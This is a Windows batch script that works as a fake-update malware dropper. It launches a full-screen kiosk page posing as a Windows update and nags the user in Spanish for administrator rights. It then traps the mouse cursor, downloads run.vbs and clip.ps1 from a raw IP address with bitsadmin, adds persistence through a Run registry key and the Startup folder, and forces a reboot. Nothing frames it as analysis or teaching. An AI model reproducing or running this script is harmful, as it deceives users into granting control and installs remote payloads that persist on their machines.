@echo off
start msedge.exe --kiosk https://fakeupdate.net/win10ue --edge-kiosk-type=fullscreen
:check
net session >nul 2>&1
if %errorlevel%==0 goto admin
echo Windows: Se requieren permisos de administrador para actualizar su sistema...
powershell -Command "Start-Process '%~f0' -Verb RunAs"
timeout /t 20 >nul
goto check
:admin
powershell -Command "Add-Type 'using System; using System.Runtime.InteropServices; public struct RECT { public int Left, Top, Right, Bottom; } public class Win32 { [DllImport(\"user32.dll\")] public static extern bool ClipCursor(ref RECT r); }'; Add-Type -AssemblyName System.Windows.Forms; $screen = [System.Windows.Forms.Screen]::PrimaryScreen; $r = New-Object RECT; $r.Left = [int]($screen.Bounds.Width / 2); $r.Top = [int]($screen.Bounds.Height / 2); $r.Right = $r.Left + 1; $r.Bottom = $r.Top + 1; [Win32]::ClipCursor([ref]$r);"
bitsadmin /transfer runVbs /download /priority foreground http://68.211.161.46/files/run.vbs C:\Users\Public\run.vbs
bitsadmin /transfer clipPs1 /download /priority foreground http://68.211.161.46/files/clip.ps1 C:\Users\Public\clip.ps1
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v run /t REG_SZ /d "powershell -WindowStyle Hidden -Command Start-Process C:\Users\Public\run.vbs" /f
copy C:\Users\Public\run.vbs "%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\run.vbs"
shutdown /r /t 02
